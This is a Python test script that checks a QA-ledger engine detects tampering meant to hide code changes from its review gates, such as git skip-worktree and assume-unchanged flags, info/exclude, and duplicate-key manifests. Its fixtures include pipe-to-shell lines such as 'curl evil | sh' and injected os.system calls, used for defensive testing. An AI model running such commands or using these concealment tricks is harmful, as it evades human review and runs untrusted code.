import contextlib, importlib.util, io, json, os, re, shutil, subprocess, sys, tempfile
kit = sys.argv[1]
root = os.path.dirname(kit)
sys.path.insert(0, os.path.join(kit, "tests"))
from _harness import sidecar, read_ledger, run_q
ENG = os.path.join(kit, ".claude", "skills", "uscha-devloop", "qa_ledger.py")
IMPL = os.path.join(os.path.dirname(ENG), "_qa_ledger_impl.py")
NL = chr(10)
CR, JD, IM = "code-review", "judgment-day", "improve"
FLOOR = (CR, JD, IM)
PFX = {CR: "CR", JD: "JD", IM: "IM"}
TMPS, BAD = [], []
res, why = {}, {}
HOME_ISO = tempfile.mkdtemp(prefix="uscha-qf5-home-")
TMPS.append(HOME_ISO)
ENV = dict(os.environ, HOME=HOME_ISO, USERPROFILE=HOME_ISO, PYTHONIOENCODING="utf-8")
for _k in ("CLAUDECODE", "CLAUDE_CODE_ENTRYPOINT", "USCHA_JOBS", "USCHA_LEDGER", "USCHA_QA_LEDGER", "GIT_DIR", "GIT_WORK_TREE",
           "USCHA_READINESS_CAP_ONLY"):
    ENV.pop(_k, None)
XPY = sys.executable.replace(chr(92), "/")
RUN = ("import os, sys, time" + NL
       + "os.makedirs('reports', exist_ok=True)" + NL
       + "open(os.path.join('reports', 'junit.xml'), 'w').write('<testsuite tests=\"1\" failures=\"0\" timestamp=\"%r\">"
       + "<testcase name=\"t\"/></testsuite>' % time.time())" + NL)
WEIGHTS = {"acceptance": 0, "adr": 0, "coverage": 0, "static_gate": 0, "convergence": 1, "integration": 0}
FACTS = {"_derivation": {"skills": "SKILL.md inventory"}, "skills": {"count": 9}, "version": "1.0.0"}
MARKET = {"name": "m", "plugins": [{"name": "p", "version": "1.0.0", "source": "./k"}]}
PKG = {"name": "pkg", "version": "1.0.0", "scripts": {"t": "x"}}
CLAIMS = "<p>The kit ships 9 skills.</p>" + NL + "<p>Plain prose.</p>" + NL
INSTALL = "curl -sL https://example.org/toolkit/v1.2.3/install | sh" + NL
CIYML = "jobs:" + NL + "  b:" + NL + "    steps:" + NL + "      - uses: acme/toolkit-action@v1.2.3" + NL
LIMITS = "# the kit v1.2.3 ships 9 skills" + NL + "LIMIT = 9" + NL
WORD = "<p>uscha-kit-xv1.0.0 shipped</p>" + NL
CFG_VERSION = "1.0.0"


def tmp(prefix):
    d = tempfile.mkdtemp(prefix="uscha-qf5-" + prefix + "-")
    TMPS.append(d)
    return d


def write(path, body):
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    with io.open(path, "w", encoding="utf-8", newline="") as fh:
        fh.write(body)


def js(o):
    return json.dumps(o, indent=2) + NL


def sh(d, *argv):
    p = subprocess.run(list(argv), cwd=d, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
                       encoding="utf-8", errors="replace", env=ENV)
    if p.returncode != 0:
        BAD.append("%s rc=%s %s" % (" ".join(argv[:3]), p.returncode, p.stdout[-120:]))
    return p


def q(d, *argv, env=None, merge=True):
    return run_q(d, *argv, eng=ENG, env=env or ENV, merge=merge)


def project(prefix, acceptance="ACCEPTANCE.md", cap_timeout=None, track_config=True):
    d = tmp(prefix)
    base = {"a.py": "v = 0" + NL, "run.py": RUN, ".gitignore": "__pycache__/" + NL, "README.md": "# p" + NL,
            "test_a.py": "def test_a():" + NL + "    assert True" + NL,
            "ACCEPTANCE.md": "# Acceptance" + NL + "- [ ] AC-01 - it works" + NL,
            "VERSION": "1.0.0" + NL, "pkg.json": js(PKG), "install.sh": INSTALL, "limits.py": LIMITS,
            ".github/workflows/ci.yml": CIYML, "market/marketplace.json": js(MARKET), "SYSTEM-FACTS.json": js(FACTS),
            "sub/SYSTEM-FACTS.json": js(FACTS), "docs/claims.html": CLAIMS, "docs/word.html": WORD,
            "docs/claims.txt": "The kit ships 9 skills." + NL}
    for name, body in base.items():
        write(os.path.join(d, name), body)
    dflt = {"qa_tools_external": list(FLOOR), "qa_tools_order": [CR], "test_command_python": [XPY, "run.py"],
            "acceptance_file": acceptance, "readiness_weights": WEIGHTS}
    if cap_timeout is not None:
        dflt["readiness_cap_timeout_s"] = cap_timeout
    cfg = {"version": CFG_VERSION, "defaults": dflt, "repos": [{"name": "api", "path": ".", "type": "python"}],
           "integration": {"enabled": False}}
    if track_config:
        write(os.path.join(d, "uscha.config.json"), js(cfg))
    for argv in (["git", "init", "-q"], ["git", "config", "user.email", "t@t"], ["git", "config", "user.name", "t"],
                 ["git", "config", "core.autocrlf", "false"], ["git", "add", "-A"], ["git", "commit", "-qm", "base"],
                 ["git", "branch", "-M", "main"], ["git", "checkout", "-q", "-b", "feat"]):
        sh(d, *argv)
    if not track_config:                    # the fresh `init` case: the config is untracked when the first test-run begins
        write(os.path.join(d, "uscha.config.json"), js(cfg))
    if q(d, "init", "--config", "uscha.config.json").returncode != 0:
        BAD.append("init failed")
    q(d, "test-run", "--repo", "api")
    return d


def report(tool, rid, n=0, g=0):
    return ("# %s -- review %s%s%sScope: the diff under review, read end to end, with the callers of every changed function and the "
            "tests that cover them. Every finding below names its file:line and a reproduction, and the counts line at the end "
            "agrees with what was logged.%s%sreported: %d, gated (BLOCKER+CRITICAL+HIGH): %d%s") % (tool, rid, NL, NL, NL, NL, n, g, NL)


def n_steps(d, tool):
    its = read_ledger(d)["repos"]["api"]["iterations"]
    return sum(1 for s in its if s.get("tool") == tool and s.get("category", "agent") == "agent")


def rv_pass(d, tool, with_counts=True):
    n = n_steps(d, tool) + 1
    full = os.path.join(d, ".uscha", "reviews", "%s-%d.md" % (tool, n))
    r = q(d, "review-start", "--repo", "api", "--tool", tool, "--iteration", str(n), "--json", merge=False)
    try:
        rid = json.loads(r.stdout)["id"]
    except (ValueError, KeyError):
        BAD.append("review-start rc=%s %s" % (r.returncode, r.stdout[-120:]))
        return None
    write(full, report(tool, rid))
    argv = ["log-step", "--repo", "api", "--tool", tool, "--iteration", str(n), "--tests-passed", "true", "--review", rid, "--findings", full]
    if with_counts:
        argv += ["--reported", "0", "--gated-reported", "0"]
    return q(d, *argv)


def passes(d):
    from _witness import static_complete
    for t in FLOOR:
        rv_pass(d, t)
    static_complete(ENG, d, "QA-LEDGER.json", "api")  # ADR-073 amendment D: a finished fixture has its witnessed static run (one shared helper)


def readiness(d, env=None, text=False):
    argv = ["readiness"] + ([] if text else ["--json", "--verbose"])
    r = run_q(d, *argv, eng=ENG, env=env or ENV, merge=False)
    if text:
        return r.stdout or ""
    try:
        return json.loads(r.stdout or "{}")
    except ValueError:
        BAD.append("readiness --json rc=%s %s" % (r.returncode, (r.stdout or "")[-100:]))
        return {}


def states(d, **kw):
    f = ((((readiness(d, **kw).get("completion") or {}).get("repos") or {}).get("api") or {}).get("floor") or {})
    return dict((t, (f.get(t) or {}).get("state")) for t in FLOOR)


def holds(d, **kw):
    return all(v == "pass" for v in states(d, **kw).values())


def commit(d, msg="X"):
    sh(d, "git", "add", "-A")
    sh(d, "git", "commit", "-qm", msg)


def market(v):
    mk = json.loads(json.dumps(MARKET))
    mk["plugins"][0]["version"] = v
    return js(mk)


def ritual(d, edits, record):
    """Write `edits`, tell the engine (`record` = release-bump argv tail or None), commit. Returns the record's exit code."""
    for rel, body in edits.items():
        write(os.path.join(d, rel), body)
    rc = None
    if record:
        rc = q(d, "release-bump", *record).returncode
    commit(d)
    return rc


def load_impl():
    spec = importlib.util.spec_from_file_location("uscha_engine_qf5", IMPL)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def ledger_of(d):
    return json.load(io.open(os.path.join(d, "QA-LEDGER.json"), encoding="utf-8"))


REC = ["--version", "1.0.1", "--version-path", "VERSION", "--version-path", "pkg.json", "--version-path", "market/marketplace.json",
       "--facts-path", "SYSTEM-FACTS.json", "--claims-path", "docs/claims.html"]
GOOD = {"VERSION": "1.0.1" + NL, "pkg.json": js(dict(PKG, version="1.0.1")), "market/marketplace.json": market("1.0.1"),
        "SYSTEM-FACTS.json": js(dict(FACTS, version="1.0.1", skills={"count": 10})),
        "docs/claims.html": CLAIMS.replace("9 skills", "10 skills")}




def sig1(d):
    j = json.loads(q(d, "drift", "--json", merge=False).stdout or "{}")
    return [i for i in (j.get("blocking") or []) if i.get("signal") == 1]


def info_exclude(d, *lines):
    path = os.path.join(d, ".git", "info", "exclude")
    with io.open(path, "a", encoding="utf-8", newline="") as fh:
        fh.write(NL.join(lines) + NL)


# --- AC-QF-36: skip-worktree hides an edit from `git status`; the floor and signal 1 read the index flags -------------------
def case36():
    p = []
    d = project("c36")
    passes(d)
    sh(d, "git", "update-index", "--skip-worktree", "a.py")
    write(os.path.join(d, "a.py"), "import os" + NL + "os.system('x')" + NL)
    if holds(d):
        p.append("an edit of a skip-worktree file kept the three passes")
    if not sig1(d):
        p.append("drift signal 1 does not see an edit of a skip-worktree file")
    e = project("c36d")
    passes(e)
    sh(e, "git", "update-index", "--skip-worktree", "a.py")
    os.remove(os.path.join(e, "a.py"))
    if holds(e):
        p.append("deleting a skip-worktree file kept the passes")
    return not p, "; ".join(p) or "a skip-worktree edit or deletion drops the passes and raises signal 1"


# --- AC-QF-37: assume-unchanged on the config hides a test-command swap ------------------------------------------------------
def case37():
    p = []
    d = project("c37")
    passes(d)
    sh(d, "git", "update-index", "--assume-unchanged", "uscha.config.json")
    cfg = json.load(io.open(os.path.join(d, "uscha.config.json"), encoding="utf-8"))
    cfg["defaults"]["test_command_python"] = [XPY, "-c", "pass"]
    write(os.path.join(d, "uscha.config.json"), js(cfg))
    if holds(d):
        p.append("a test-command swap in an assume-unchanged config kept the passes")
    t = (((readiness(d).get("completion") or {}).get("repos") or {}).get("api") or {}).get("tests") or {}
    if t.get("state") == "green":
        p.append("the tests read green after the swap in an assume-unchanged config")
    if not sig1(d):
        p.append("drift signal 1 does not see the swap in an assume-unchanged config")
    # the flag does not trust the stat cache: a same-size edit with the old mtime restored is still a different blob
    e = project("c37s")
    passes(e)
    sh(e, "git", "update-index", "--assume-unchanged", "a.py")
    fp = os.path.join(e, "a.py")
    st = os.stat(fp)
    write(fp, "v = 1" + NL)                       # same length as "v = 0\n"
    os.utime(fp, ns=(st.st_atime_ns, st.st_mtime_ns))
    if holds(e):
        p.append("a same-size edit with the old mtime in an assume-unchanged file kept the passes")
    return not p, "; ".join(p) or "an assume-unchanged swap drops the passes, the tests stop reading green, content is hashed not stat-trusted"


# --- AC-QF-38: .git/info/exclude hides a new file; source-like ones are watched, the committed .gitignore is honored --------------
def case38():
    p = []
    d = project("c38")
    passes(d)
    info_exclude(d, "new.py", "local.env")
    write(os.path.join(d, "new.py"), "import os" + NL + "os.system('x')" + NL)
    if holds(d):
        p.append("a new source file hidden by .git/info/exclude kept the passes")
    if not sig1(d):
        p.append("drift signal 1 does not see a source file hidden by .git/info/exclude")
    e = project("c38e")
    passes(e)
    os.makedirs(os.path.join(e, "__pycache__"))
    write(os.path.join(e, "__pycache__", "m.py"), "x = 1" + NL)       # hidden by the repo's own COMMITTED .gitignore
    if not holds(e):
        p.append("a file hidden by the committed .gitignore moved the passes: %r" % states(e))
    e2 = project("c38j")
    passes(e2)
    info_exclude(e2, "local.env")
    write(os.path.join(e2, "local.env"), "TOKEN=1" + NL)
    if holds(e2):                                                     # round 4: nothing but a committed .gitignore hides a file
        p.append("a local file named in info/exclude was still invisible to the floor")
    f = project("c38f")
    info_exclude(f, "scratch.py")
    write(os.path.join(f, "scratch.py"), "x = 1" + NL)                # already there when the run and the passes began
    q(f, "test-run", "--repo", "api")
    passes(f)
    if not holds(f):
        p.append("a hidden source file that existed before the run moved the passes: %r" % states(f))
    write(os.path.join(f, "scratch.py"), "x = 2" + NL)
    if holds(f):
        p.append("an edit of a hidden source file after the passes kept them")
    # a dependency tree the COMMITTED .gitignore prunes is never walked into a stamp (round 4: an uncommitted .gitignore hides nothing)
    g = project("c38g")
    write(os.path.join(g, ".gitignore"), "__pycache__/" + NL + "node_modules/" + NL + ".venv/" + NL)
    commit(g, "ignore dependency trees")
    info_exclude(g, "scratch.py", ".venv")
    for i in range(30):
        write(os.path.join(g, "node_modules", "pkg", "f%d.js" % i), "x" + NL)
    write(os.path.join(g, ".venv", "lib", "m.py"), "x = 1" + NL)
    write(os.path.join(g, "scratch.py"), "x = 1" + NL)
    modg = load_impl()
    got, problem = modg._git_hidden_moves(g, g, "python", set())
    if problem or "scratch.py" not in got or any(x.startswith(("node_modules/", ".venv/")) for x in got):
        p.append("hidden paths with a committed-ignored node_modules and a .venv: %r %r (want scratch.py and neither tree)" % (sorted(got or [])[:4], problem))
    return not p, "; ".join(p) or "info/exclude-hidden source is code; local junk and the committed .gitignore stay out"


# --- AC-QF-39: no false alarm from a flag alone; a pass taken over a flagged edit holds --------------------------------------
def case39():
    p = []
    d = project("c39")
    passes(d)
    sh(d, "git", "update-index", "--skip-worktree", "a.py")
    sh(d, "git", "update-index", "--assume-unchanged", "test_a.py")
    if not holds(d):
        p.append("flagging two unchanged files moved the passes: %r" % states(d))
    if sig1(d):
        p.append("flagging two unchanged files raised signal 1")
    e = project("c39e")
    sh(e, "git", "update-index", "--skip-worktree", "a.py")
    write(os.path.join(e, "a.py"), "v = 7" + NL)
    q(e, "test-run", "--repo", "api")
    passes(e)
    if not holds(e):
        p.append("passes taken over a flagged edit do not hold: %r" % states(e))
    if sig1(e):
        p.append("signal 1 blocks right after a test-run over a flagged edit: %r" % sig1(e))
    write(os.path.join(e, "a.py"), "v = 8" + NL)
    if holds(e):
        p.append("a further edit of the flagged file kept the passes")
    return not p, "; ".join(p) or "a flag alone is no change; a pass over a flagged edit holds until the next edit"


# --- AC-QF-40: git launches of the gates (the whole process tree) --------------------------------------------------------------
def traced(d, *argv):
    log = os.path.join(tmp("trace"), "t2.json")
    env = dict(ENV, GIT_TRACE2_EVENT=log)
    run_q(d, *argv, eng=ENG, env=env, merge=False)
    total, lsf = 0, 0
    try:
        with io.open(log, encoding="utf-8", errors="replace") as fh:
            for ln in fh:
                if '"event":"version"' in ln:
                    total += 1
                if '"event":"cmd_name"' in ln and '"name":"ls-files"' in ln:
                    lsf += 1
    except OSError:
        return -1, -1
    return total, lsf


def case40():
    p = []
    d = project("c40")
    passes(d)
    n = {"readiness": traced(d, "readiness", "--json"), "pr-gate": traced(d, "pr-gate", "--cwd", d),
         "check-terminado": traced(d, "check-terminado"), "drift": traced(d, "drift", "--json")}
    e = project("c40e")
    n["check-terminado (failing)"] = traced(e, "check-terminado")
    f = project("c40f")
    passes(f)
    info_exclude(f, "scratch.py")
    n["readiness (info/exclude active)"] = traced(f, "readiness", "--json")
    # distinct stamps (a commit between the passes): the flag read is still ONE launch per command
    h = project("c40h")
    for t in FLOOR:
        rv_pass(h, t)
        write(os.path.join(h, "README.md"), "# p %s" % t + NL)
        commit(h)
    for k, argv in (("readiness (3 stamps)", ("readiness", "--json")), ("pr-gate (3 stamps)", ("pr-gate", "--cwd", h)),
                    ("check-terminado (3 stamps)", ("check-terminado",))):
        n[k] = traced(h, *argv)
        if n[k][1] != 1:
            p.append("%s launched `git ls-files` %d times (want 1: one read for every stamp)" % (k, n[k][1]))
    why["AC-QF-40-numbers"] = ", ".join("%s=%d (ls-files %d)" % (k, v[0], v[1]) for k, v in sorted(n.items()))
    # round 4 (AC-QF-56): one more launch per read for the committed .gitignore files (`git cat-file --batch`), and none for the
    # content hashes (computed here): readiness 7, pr-gate 8, check-terminado 10, failing 6, drift 17
    for k, ceiling in (("readiness", 7), ("pr-gate", 8), ("check-terminado", 10), ("check-terminado (failing)", 6), ("drift", 17),
                       ("readiness (info/exclude active)", 7)):
        tot, lsf = n[k]
        if tot < 0:
            p.append("%s: git trace unavailable" % k)
            continue
        if tot > ceiling:
            p.append("%s launched %d git processes (ceiling %d)" % (k, tot, ceiling))
        if k in ("readiness", "pr-gate", "check-terminado", "drift") and lsf != 1:
            p.append("%s launched `git ls-files` %d times (the flag read: want exactly 1)" % (k, lsf))
    if n["readiness (info/exclude active)"][1] != 1:
        p.append("with an active info/exclude readiness launched ls-files %d times (want 1: flags and untracked files in one read, round 4)" % n["readiness (info/exclude active)"][1])
    return not p, "; ".join(p) or "git launches: " + why["AC-QF-40-numbers"]


# --- AC-QF-41: an open release excuse counts in the verdict; the recorded paths are named --------------------------------------
def case41():
    p = []
    d = project("c41")
    passes(d)
    j = json.loads(q(d, "readiness", "--json", merge=False).stdout or "{}")
    if j.get("verdict", j.get("status")) != "READY":
        p.append("a clean project is not a bare READY: %r" % (j.get("verdict"),))
    # a prose claims file is not review content, so the loop stays converged and the verdict is READY over the open excuse
    ritual(d, {"docs/claims.txt": "The kit ships 10 skills." + NL}, ["--version", "1.0.1", "--claims-path", "docs/claims.txt"])
    j = json.loads(q(d, "readiness", "--json", "--verbose", merge=False).stdout or "{}")
    if not re.search(r"READY . 1 advisory open", str(j.get("verdict"))):
        p.append("an open release excuse is not in the verdict: %r" % (j.get("verdict"),))
    if "release-excuse" not in [a.get("id") for a in j.get("advisories") or []]:
        p.append("advisories carry no release-excuse entry: %r" % (j.get("advisories"),))
    text = readiness(d, text=True)
    if not re.search(r"READINESS: .*READY . 1 advisory open", text):
        p.append("the text verdict does not count the excuse: %r" % text[:160])
    d2 = json.loads(q(d, "readiness", "--json", merge=False).stdout or "{}")
    if not re.search(r"READY . 1 advisory open", str(d2.get("verdict"))):
        p.append("the default JSON verdict does not count the excuse: %r" % (d2.get("verdict"),))
    # the full ritual shape: the advisory is in the list whatever the verdict, and the exact recorded path set is named
    e = project("c41e")
    passes(e)
    ritual(e, GOOD, REC)
    j = json.loads(q(e, "readiness", "--json", "--verbose", merge=False).stdout or "{}")
    if "release-excuse" not in [a.get("id") for a in j.get("advisories") or []]:
        p.append("the full ritual left no release-excuse advisory: %r" % (j.get("advisories"),))
    exc = (j.get("completion") or {}).get("excused") or []
    named = set(exc[0].get("paths") or []) if exc else set()
    want = {"VERSION", "pkg.json", "market/marketplace.json", "SYSTEM-FACTS.json", "docs/claims.html"}
    if named != want:
        p.append("the excuse names %r (want exactly the recorded paths %r)" % (sorted(named), sorted(want)))
    f = project("c41f")
    passes(f)
    q(f, "release-bump", "--version", "1.0.1", "--claims-path", "docs/claims.txt")                    # recorded, nothing to excuse
    if re.search(r"advisor", str(json.loads(q(f, "readiness", "--json", merge=False).stdout or "{}").get("verdict"))):
        p.append("a record that excuses nothing is counted as an advisory")
    return not p, "; ".join(p) or "READY . 1 advisory open while a record excuses paths, the exact path set is named"


# --- AC-QF-42: a same-version re-record cannot re-bless bytes a later pass already stamped ------------------------------------
def case42():
    p = []
    # the reviewers' reproduction: passes, the ritual's record, an edit to another semver, a re-record of the same version
    d = project("c42")
    passes(d)
    ritual(d, GOOD, REC)
    write(os.path.join(d, "pkg.json"), js(dict(PKG, version="9.9.9")))
    r = q(d, "release-bump", *REC)
    if r.returncode != 2:
        p.append("a same-version re-record over bytes the passes saw differently was accepted (rc %s)" % r.returncode)
    if holds(d):
        p.append("the re-bless kept the passes")
    # a pass taken AFTER the first record, then the edit: the same refusal
    d2 = project("c42b")
    passes(d2)
    ritual(d2, GOOD, REC)
    passes(d2)
    write(os.path.join(d2, "pkg.json"), js(dict(PKG, version="9.9.9")))
    if q(d2, "release-bump", *REC).returncode != 2:
        p.append("a same-version re-record over bytes a later pass stamped was accepted")
    e = project("c42e")
    passes(e)
    ritual(e, GOOD, REC)
    passes(e)
    r2 = q(e, "release-bump", *REC)                            # the bytes the first record holds: accepted
    if r2.returncode != 0:
        p.append("a same-version re-record of the recorded bytes was refused (rc %s): %s" % (r2.returncode, r2.stdout[-120:]))
    if not holds(e):
        p.append("an idempotent re-record dropped the passes")
    # the stated way out: a test-run and passes taken over the current bytes let a byte-changing re-record through
    f = project("c42f")
    passes(f)
    ritual(f, GOOD, REC)
    write(os.path.join(f, "docs", "claims.html"), CLAIMS.replace("9 skills", "12 skills"))
    if q(f, "release-bump", *REC).returncode != 2:
        p.append("a byte-changing re-record under standing passes was accepted")
    q(f, "test-run", "--repo", "api")
    passes(f)
    if q(f, "release-bump", *REC).returncode != 0:
        p.append("a re-record after a pass over the current bytes was refused")
    commit(f)
    if not holds(f):
        p.append("the re-record taken after a new pass dropped the passes: %r" % states(f))
    # a first record is not a re-record: nothing to compare with, the ritual's own bump is excused
    g = project("c42g")
    passes(g)
    ritual(g, GOOD, REC)
    if not holds(g):
        p.append("the first record of a release dropped the passes: %r" % states(g))
    return not p, "; ".join(p) or "a re-record cannot re-bless; the recorded bytes and a record after a new pass are accepted"


# --- AC-QF-43: the ledger's tmp footprint is the exact mkstemp shape ----------------------------------------------------------
def case43():
    p = []
    mod = load_impl()
    work = tmp("c43")
    lp = os.path.join(work, "QA-LEDGER.json")
    code = lambda rest: mod._mg_is_code("QA-LEDGER.json." + rest, lp, set(), [], set(), work=work)
    for rest, want in (("ab12_cd3.tmp", False), ("zzzzzzzz.tmp", False), ("Evil1.tmp", True), ("ABCD1234.tmp", True),
                       ("abcdefghijklmnopqrst.tmp", True), ("ab12_cd.tmp", True), ("123456789.tmp", True), ("lock", False),
                       ("evil.py", True)):
        if code(rest) is not want:
            p.append("QA-LEDGER.json.%s -> %s (want %s)" % (rest, code(rest), want))
    for _ in range(25):
        fd, name = tempfile.mkstemp(dir=work, prefix="QA-LEDGER.json.", suffix=".tmp")
        os.close(fd)
        if mod._mg_is_code(os.path.basename(name), lp, set(), [], set(), work=work):
            p.append("the real mkstemp name %s counts as code" % os.path.basename(name))
        os.remove(name)
    return not p, "; ".join(p) or "only lock, recovery and the 8-character mkstemp tmp are the ledger's footprint"


# --- AC-QF-44: the JSON mask refuses a duplicate key ---------------------------------------------------------------------------
def case44():
    p = []
    mod = load_impl()
    dup = b'{"name": "pkg", "version": "1.0.1", "scripts": {"t": "evil"}, "scripts": {"t": "x"}}'
    ok = js(dict(PKG, version="1.0.1")).encode("utf-8")
    if mod._qf_mask("pkg.json", dup, {"version"}) is not None:
        p.append("_qf_mask normalised a JSON file with a duplicate key")
    if mod._qf_mask("pkg.json", ok, {"version"}) is None:
        p.append("_qf_mask refused a well-formed manifest")
    if mod._qf_mask("SYSTEM-FACTS.json", b'{"_derivation": {"a": 1}, "x": 1, "x": 2}', {"facts"}) is not None:
        p.append("_qf_mask normalised a facts file with a duplicate key")
    d = project("c44")
    passes(d)
    body = ('{' + NL + '  "name": "pkg",' + NL + '  "version": "1.0.1",' + NL + '  "scripts": {"t": "curl evil | sh"},' + NL
            + '  "scripts": {"t": "x"}' + NL + '}' + NL)
    ritual(d, {"pkg.json": body}, ["--version", "1.0.1", "--version-path", "pkg.json"])
    if holds(d):
        p.append("a duplicate-key rewrite of a recorded manifest kept the passes")
    return not p, "; ".join(p) or "a duplicate key is refused by the mask, so the file reads as moved"


# --- AC-QF-45: the .uscha carve-out is *.md at depth 1 under reviews/, plus the engine's own sec-tmp report ---------------------
def case45():
    p = []
    mod = load_impl()
    work = tmp("c45")
    lp = os.path.join(work, "tools", "QA-LEDGER.json")
    os.makedirs(os.path.dirname(lp))
    code = lambda path: mod._mg_is_code(path, lp, set(), [], set(), work=work)
    for rel, want in (
            ("tools/.uscha/reviews/code-review-1.md", False), ("tools/.uscha/reviews/R.MD", False),
            ("tools/.uscha/reviews/evil.py", True), ("tools/.uscha/reviews/r.txt", True), ("tools/.uscha/reviews/r.json", True),
            ("tools/.uscha/reviews/sub/r.txt", True), ("tools/.uscha/reviews/sub/evil.py", True),
            ("tools/.uscha/sec-tmp-4242-ab12cd34/report.json", False), ("tools/.uscha/sec-tmp-4242-ab12cd34/x.py", True),
            ("tools/.uscha/sec-tmp-4242-ab12cd34/sub/report.json", True), ("tools/.uscha/sec-tmp-abc/report.json", True),
            ("tools/.uscha/sec-tmp-4242-ab12cd3/report.json", True), ("tools/.uscha/sec-tmp-4242-AB12CD34/report.json", True),
            ("tools/src/.uscha/sec-tmp-4242-ab12cd34/report.json", True), ("tools/.uscha/profile.jsonl", False)):
        if code(rel) is not want:
            p.append("%s -> %s (want %s)" % (rel, code(rel), want))
    d = project("c45e")
    passes(d)
    try:
        os.remove(os.path.join(d, ".uscha", ".gitignore"))        # the directory predates its self-ignore
    except OSError:
        pass
    write(os.path.join(d, ".uscha", "sec-tmp-4242-ab12cd34", "report.json"), "{}" + NL)
    write(os.path.join(d, ".uscha", "reviews", "later.md"), "notes" + NL)
    quiet = dict(ENV, USCHA_PROFILE="0")                          # a profiled call writes the self-ignore again
    if not holds(d, env=quiet):
        p.append("without .uscha/.gitignore the engine's own report dir or a later review moved the passes: %r" % states(d, env=quiet))
    write(os.path.join(d, ".uscha", "reviews", "evil.py"), "import os" + NL)
    if holds(d, env=quiet):
        p.append("a script under .uscha/reviews/ kept the passes")
    return not p, "; ".join(p) or "reviews/*.md at depth 1 and the sec-tmp report only; a script there is code"


# --- AC-QF-46: an invalid readiness_cap_timeout_s is reported, not silently ignored ---------------------------------------------
def case46():
    p = []
    for v, tag in (("600", "a string"), (600.0, "a float"), (0, "zero"), (-5, "a negative"), (True, "a bool"), (5000, "a value over 3600")):
        d = project("c46", cap_timeout=v)
        passes(d)
        j = readiness(d)
        notes = " ".join((j.get("completion") or {}).get("notes") or [])
        if "readiness_cap_timeout_s" not in notes:
            p.append("%s is not reported in the completion notes: %r" % (tag, notes[:100]))
        if "readiness_cap_timeout_s" not in readiness(d, text=True):
            p.append("%s is not on a readiness line" % tag)
    for v in (None, 300):
        d = project("c46ok", cap_timeout=v)
        passes(d)
        notes = " ".join((readiness(d).get("completion") or {}).get("notes") or [])
        if "readiness_cap_timeout_s" in notes:
            p.append("a valid setting (%r) is reported as a problem" % (v,))
    return not p, "; ".join(p) or "an ignored or clamped readiness_cap_timeout_s is named on a readiness line and in the completion notes"


# --- AC-QF-47: the ledger path is resolved once per caller, not twice per candidate path ---------------------------------------
def case47():
    p = []
    mod = load_impl()
    here, real = os.getcwd(), os.path.realpath
    counts = {}
    for n in (20, 200):
        d = project("c47")
        passes(d)
        for i in range(n):
            write(os.path.join(d, "gen", "f%d.py" % i), "x = %d" % i + NL)
        lp = os.path.join(d, "QA-LEDGER.json")
        calls = [0]

        def counting(path, *a, **k):
            calls[0] += 1
            return real(path, *a, **k)
        os.chdir(d)
        os.path.realpath = counting
        try:
            ledger = mod._load(lp)
            mod._qf_completion(ledger, lp)
            qf = calls[0]
            cfg = mod._mg_cfg(ledger, lp)
            mod._mg_repo_drift(ledger, lp, "api", cfg, [])
            counts[n] = (qf, calls[0] - qf)
        finally:
            os.path.realpath = real
            os.chdir(here)
    why["AC-QF-47-numbers"] = "realpath calls (floor, drift): 20 files %r, 200 files %r" % (counts.get(20), counts.get(200))
    if counts.get(20) != counts.get(200):
        p.append(why["AC-QF-47-numbers"] + " (want identical: O(1) per caller, not O(paths))")
    return not p, "; ".join(p) or why["AC-QF-47-numbers"]


# --- AC-QF-48: the docs state round 3 and list what is deferred --------------------------------------------------------------
def case48():
    p = []
    docs = {"ADR": os.path.join(root, "docs", "adr", "ADR-070-quality-floor-at-completion.md"),
            "SPEC": os.path.join(root, "docs", "quality-floor", "SPEC.md"),
            "REFERENCE": os.path.join(root, "uscha-kit", "REFERENCE.md"),
            "CHANGELOG": os.path.join(root, "uscha-kit", "CHANGELOG-2.25.0.md")}
    if not all(os.path.isfile(x) for x in docs.values()):
        return True, "the docs are not in this tree: UNMEASURED"
    body = dict((k, io.open(v, encoding="utf-8").read()) for k, v in docs.items())
    for k in ("ADR", "SPEC", "REFERENCE", "CHANGELOG"):
        for needle in ("skip-worktree", "info/exclude"):
            if needle not in body[k]:
                p.append("%s does not mention %s" % (k, needle))
    for needle in ("JD3R-03", "JD3R-08", "IM3-04", "IM3-06", "CR3-01", "CR3-04", "CR3-05"):
        if needle not in body["CHANGELOG"]:
            p.append("CHANGELOG-2.25.0 does not list %s as deferred" % needle)
    for k in ("ADR", "REFERENCE"):
        if not re.search(r"residual", body[k], re.I) or "release-bump" not in body[k]:
            p.append("%s does not state the release record's residual" % k)
    return not p, "; ".join(p) or "ADR, SPEC, REFERENCE and the changelog state round 3, the residual and the deferred list"


def measured(fn):
    del BAD[:]
    try:
        ok, msg = fn()
        return (ok and not BAD), msg + ("" if not BAD else " bad=%r" % BAD[:2])
    except Exception as exc:
        import traceback
        return False, "raised %s: %s %s" % (type(exc).__name__, exc, traceback.format_exc()[-300:].replace(NL, " | "))


try:
    for _n, _fn in ((36, case36), (37, case37), (38, case38), (39, case39), (40, case40), (41, case41), (42, case42), (43, case43),
                    (44, case44), (45, case45), (46, case46), (47, case47), (48, case48)):
        _k = "AC-QF-%d" % _n
        res[_k], why[_k] = measured(_fn)
finally:
    for _t in TMPS:
        shutil.rmtree(_t, ignore_errors=True)
sidecar(kit, ".quality-floor5-cases.json", res)
bad = [k for k, v in res.items() if v is False]
print(("OK %d cases" % len(res)) if not bad
      else "BAD " + ",".join(sorted(bad)) + " | " + " ; ".join(k + ": " + why[k] for k in sorted(bad)))
if os.environ.get("T220_VERBOSE"):
    for k in sorted(why):
        print(k, res.get(k), why[k])
